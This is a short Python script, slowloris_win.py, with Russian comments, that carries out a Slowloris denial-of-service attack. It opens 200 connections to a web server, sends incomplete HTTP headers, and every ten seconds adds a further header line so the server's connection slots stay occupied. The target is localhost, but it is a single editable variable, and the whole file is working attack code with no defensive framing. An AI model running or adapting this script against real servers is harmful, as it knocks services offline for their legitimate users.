# slowloris_win.py
import socket, time, random

target_host = "127.0.0.1"
target_port = 80
num_sockets = 200  # Количество соединений

sockets = []
for _ in range(num_sockets):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(4)
        s.connect((target_host, target_port))
        # Отправляем неполный заголовок
        s.send(f"GET /?{random.randint(0, 2000)} HTTP/1.1\r\n".encode())
        s.send(f"Host: {target_host}\r\n".encode())
        s.send("User-Agent: Mozilla/5.0\r\n".encode())
        sockets.append(s)
    except:
        pass

print(f"Открыто {len(sockets)} соединений. Поддерживаем их...")
while True:
    for s in list(sockets):
        try:
            # Периодически отправляем частичный заголовок, чтобы соединение не закрылось
            s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode())
        except:
            sockets.remove(s)
    time.sleep(10)  # Отправка каждые 10 секунд
    